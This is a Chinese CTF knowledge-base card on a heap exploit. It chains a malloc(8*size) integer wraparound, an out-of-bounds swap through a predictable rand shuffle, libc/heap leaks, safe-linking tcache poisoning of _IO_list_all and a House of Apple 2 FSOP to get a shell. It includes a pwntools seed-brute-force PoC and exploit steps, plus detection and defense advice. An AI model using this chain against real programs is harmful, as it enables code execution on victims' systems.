---
id: binary-pwn-heap-malloc-size-wrap-shuffle-oob-swap-fsop
title: malloc(8*size) 乘法回绕后逻辑长度与实际分配不一致：用 shuffle 交换越界换出 libc/堆指针，safe-linking 投毒后 FSOP
type: scenario
domain: binary
path: binary/pwn/heap
technique: malloc-size-wrap-logical-length-shuffle-oob-swap-fsop
tags:
- pwn
- heap
- integer-overflow
- oob
- shuffle
- rand
- tcache
- safe-linking
- fsop
- house-of-apple
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1167
  verified_at: '2026-12-13T15:28:53+08:00'
  notes: 已对照原文与唯一图片核对：malloc(8*size)回绕、shuffle越界交换、种子爆破与exp流程一致；libc偏移与fake FILE字段按exp记录未复跑
url: /docs/binary/pwn/heap/binary-pwn-heap-malloc-size-wrap-shuffle-oob-swap-fsop/
draft: false
kb_aliases:
- randArray
- 乘法回绕 8*size
- 逻辑长度与实际分配不一致
- shuffle 交换越界
- 交换式堆原语
- srand 种子爆破交换序列
- 2-cycle 交换还原
- 交换投毒 tcache
- _IO_wfile_jumps FSOP
---

## 一句话结论

程序用 `scanf("%llu",&size); ptr = malloc(8*size)` 创建数组，取 `size=0x800000000000000F` 时 `8*size` 在 64 位下回绕为 `0x78`：实际只分配 0x78 字节，但全局 `size` 仍是天文数字，所有基于 `v1 < size` 的操作（尤其 shuffle 的 `swap(ptr[i], ptr[rand()%v1])`）都失去上界保护，成为可跨越多块堆内存的 qword 交换原语；由于 seed 可设、libc `rand()` 序列可离线模拟，爆破出满足所需置换的 seed 后，用"换出—读出—再换回"的 2-cycle 手法泄漏 libc 与堆地址，再把 safe-linking 编码的 `_IO_list_all` 换进空闲 0x100 块的 fd 完成 tcache 投毒，布置 fake FILE 后退出触发 `_IO_wfile_jumps` 链拿到 shell。

## 原理

- **乘法回绕**：`0x800000000000000F * 8 = 0x4000000000000078`，截断到 64 位为 `0x78`。malloc 只分配 0x78 字节（chunk 0x80），而程序保存的 `size` 仍是 `0x800000000000000F`。
- **逻辑长度与实际分配不一致**：后续所有索引/长度校验都与这个巨大 `size` 比较（`v1 < size` 恒真），实际可用区却只有 0x78 字节。数组在逻辑上覆盖了从 `ptr` 往上的整个地址空间——相邻堆块、tcache 链、其他分配都落在"数组范围内"。
- **交换原语**：shuffle 功能读入 `v1`，做 `v1` 轮 `swap(ptr[i], ptr[rand()%v1])`。`v1=17` 时下标为 0..16：`ptr[15]` 越过 0x78 用户区，落到下一 chunk 头的 size 字段；`ptr[16]` 落在下一块用户数据处（若该块已 free，即 fd 指针）。因此这不是普通越界写，而是"把目标 qword 换进可 show 的槽位、再把伪造值换回目标槽位"的可控换位原语。
- **rand 序列可预测/可控制**：交换下标全部由 `rand()%v1` 决定。程序提供 seed 接口（exp 中 `seed(1404865)`），攻击者可用 `ctypes.CDLL` 加载目标 libc，`srand` 后按同样循环模拟置换，爆破出满足特定条件的 seed。exp 的 `getseed()` 寻找的性质是：17 槽置换 P 固定第 15 槽，且第 16 槽与某个可读槽构成 2-cycle——这样第一次 shuffle 把 fd 换进可读槽泄漏，第二次同 seed shuffle 恰好换回，堆结构无损。
- **两阶段泄漏**：`add` 两个 0x410 块并 `delete` 其中一个制造 unsorted bin，`shuff(17)` 把 fd/bk（libc 指针）换进数组读出，得 `libc_base = 泄漏值 - 0x21ace0`（偏移按目标 libc，exp 值）；再 `shuff(17)` 还原。之后 `add(0,0x100)` 并用 `shuff(19)`（更大 v1 触及更远槽位）以同法泄漏堆地址，减固定偏移得到 heap_base。
- **交换投毒 tcache**：把 `((chunk_addr>>12) ^ _IO_list_all)`（safe-linking 编码）先 `edit` 进数组槽位，`shuff(17)` 换进相邻空闲 0x100 块（`delete` 后）的 fd；随后两次同尺寸 `add`：第一次拿回相邻空闲块并写入 fake `_IO_FILE`（`_flags='  sh'`、`_IO_write_ptr > _IO_write_base`、`_wide_data` 自指、`_wide_vtable->__doallocate=system`、vtable=`_IO_wfile_jumps`），第二次分配到 `_IO_list_all` 处并写入 fake FILE 地址（`p64(fake_io_addr)`）。
- **exit 触发 FSOP**：`over()` 结束程序，exit 时 `_IO_flush_all_lockp` 以 `_IO_list_all` 为链头遍历 fake FILE，走 `_IO_wfile_overflow` → `_IO_wdoallocbuf` → `_wide_vtable->__doallocate(fp)`，即 `system(fp)`；fp 首字节已布置为 `"  sh"`，得到 shell。vtable 用 libc 内真实的 `_IO_wfile_jumps`，既通过 vtable 校验又借 wfile 路径进入 wide 调用（House of Apple 2 家族）。
- **为什么成立**：无符号 64 位乘法静默回绕；校验依赖"用户可影响的逻辑值"而不是实际分配大小；shuffle 的交换把 OOB 访问转化为可控换位；glibc `rand()` 行为固定且种子可设，随机化形同虚设；safe-linking 编码可逆，攻击者知道块地址即可算出合法 fd。

## 触发条件

- 程序以 `malloc(k*size)` 方式分配、但校验/循环继续使用原 `size` 值，且 `size` 可控导致乘法回绕（本例 0x800000000000000F*8=0x78）。
- 存在基于该逻辑长度的下标/交换类操作（swap/洗牌/排序），能把越界访问变成 qword 换位。
- 交换顺序来自可预测 PRNG（尤其 seed 可设或可观测），攻击者可离线模拟出所需置换。
- 能通过 add/delete 功能制造 unsorted bin 空闲块与 tcache 空闲块，且目标 libc 的偏移已知（按 exp 调整）。
- 程序退出路径会走 `_IO_flush_all_lockp`（exit/fflush），且 glibc 版本存在 House of Apple 2 可用路径。

## 利用步骤

1. 审计 `malloc(8*size)`：取使 `8*size mod 2^64` 足够小、而 `size` 巨大的值（如 0x800000000000000F → 0x78）。
2. 固定 seed：用 ctypes 加载目标 libc，`srand(候选)` 后按 shuffle 的 `rand()%v1` 逐轮模拟置换，筛出满足"目标槽固定 / 特定两槽成 2-cycle"等条件的种子，提交给程序。
3. 建立堆布局：`add` 两个 0x410 块、`delete` 一个，使相邻空闲块 fd 落在交换可及槽位。
4. 泄漏 libc：`shuff(17)` 把 unsorted fd 换进数组 → `show` 读出 → 减符号偏移；再 `shuff(17)` 换回。
5. 泄漏堆：`add(0,0x100)` 后 `shuff(19)` 换出堆指针，按 safe-linking 解码并减固定偏移。
6. 投毒：`delete` 0x100 块后把 `(chunk>>12)^_IO_list_all` 经 edit+shuff 换进其 fd；两次 `add(0x100)` 分别写入 fake FILE 与 `_IO_list_all` 指针。
7. `over()` 退出触发 flush，最终 `system("  sh")`。

## PoC

```python
from pwn import *
from ctypes import CDLL

# 1) 用目标 libc 的 rand() 预演置换，爆破 seed
lib = CDLL('./libc.so.6')
def find_seed():
    for s in range(1, 4_000_000):
        a = list(range(15)) + [0xDEAD, 0xBEAF]     # 槽 15 为相邻块头、16 为 fd 占位
        lib.srand(s)
        for j in range(17):
            k = lib.rand() % 17
            a[j], a[k] = a[k], a[j]
        if a[15] != 0xDEAD or a[16] == 0xBEAF:     # 要求 15 固定且 16 被换出
            continue
        lib.srand(s)                                # 同 seed 再置换一次
        for j in range(17):
            k = lib.rand() % 17
            a[j], a[k] = a[k], a[j]
        if a[15] == 0xDEAD and a[16] == 0xBEAF:     # P 两次后还原（2-cycle）
            return s
seed = find_seed()                                  # 题解取 1404865

io = process('./pwn')
io.sendlineafter(b'?', str(seed).encode())          # 提交 seed（接口按题）
io.sendlineafter(b'op:', b'0')
io.sendlineafter(b'?', str(0x800000000000000F).encode())   # 8*size 回绕为 0x78

# 2) 布局 + 泄漏
# add(0,0x410)/add(1,0x410)/delete(0) 后：
#   shuff(17) -> show() 读出 unsorted fd  -> libc_base = leak - 0x21ace0
#   shuff(17)  # 同 seed，换回还原
# add(0,0x100) 后：
#   shuff(19) -> show() 读出堆指针 -> heap_base = leak - 0x310

# 3) tcache 投毒 + FSOP
# delete(1)/delete(0) 后 edit 写入 ((heap_base+0x310)>>12) ^ io_list_all，shuff(17) 换进 fd
#   add(0,0x100, io_file)        # fake _IO_FILE 落在相邻空闲块
#   add(1,0x100, p64(fake_io_addr))
# over()  # 退出 flush 触发 _IO_wfile_jumps -> system("  sh")
```

说明：菜单编号、槽位偏移、libc 偏移（0x21ace0/0x21b680/0x50d70/0x1d8678）均按目标二进制与 libc 调整；fake FILE 的偏移布局（`_flags`/`_wide_data`/`_wide_vtable.__doallocate`/vtable）沿用关联卡中的 House of Apple 2 通用做法，原文 exp 未逐句解释各字段语义，本卡按 exp 记录、未复跑。

## 变体与关联

- [[binary-pwn-heap-backward-alloc-size-check-overflow-tcache-io-list-all-apple2]]：同为 tcache 毒化 `_IO_list_all` + House of Apple 2 收尾，入口原语不同（那条是空闲检查少算块头造成溢出；本条是乘法回绕 + 交换越界换位）。
- [[binary-pwn-heap-house-of-apple-2-stderr-fsop]]、[[binary-pwn-heap-tcache-poison-io-list-all-house-of-apple2]]、[[binary-pwn-heap-house-of-apple2-source-analysis-largebin-system]]：FSOP 收尾的通用字段与调用链细节。
- [[ctf-pwn-seed-overwrite-rand-sequence-replay]]、[[ctf-pwn-srand-time-rand-sequence-prediction]]、[[ctf-pwn-unseeded-rand-array-oob-bound-overwrite-ret2win]]：其他 rand 序列预测/门控场景（栈数组门控、时间种子等），机制不同。
- 变体：没有 seed 接口时可用固定种子、时间种子或首个 rand 输出反推；若交换函数把 `v1` 限制在实际元素个数，则退化失效；堆布局不同可调整 `v1` 把目标槽纳入置换。
- 边界：乘法不溢出、校验改用实际分配长度（malloc_usable_size）、PRNG 换成安全随机且不暴露种子、glibc 对 FSOP 路径加严校验时，该链需调整或失效。

## 检测与防御

- 代码审计：分配请求与逻辑大小必须同源；乘法前检查回绕（如 `if (size > SIZE_MAX/8) reject`）；所有索引/交换用实际分配长度，而非用户输入的逻辑值。
- 随机数：不要用 `rand()`/可设种子做安全相关的顺序决策；洗牌若用于安全边界，必须使用不可预测随机源且不暴露 seed 接口。
- 加固：safe-linking 只增加编码难度（编码可逆，如本例直接计算 `(addr>>12)^target`），需配合 Full RELRO、ASLR、堆隔离等；关注 `_IO_flush_all_lockp` 的 vtable/wide_vtable 校验。
- 检测：监控"超大 size 但小分配"的调用模式、退出前 `_IO_list_all` 链异常、堆上出现指向 `_IO_wfile_jumps` 的指针。
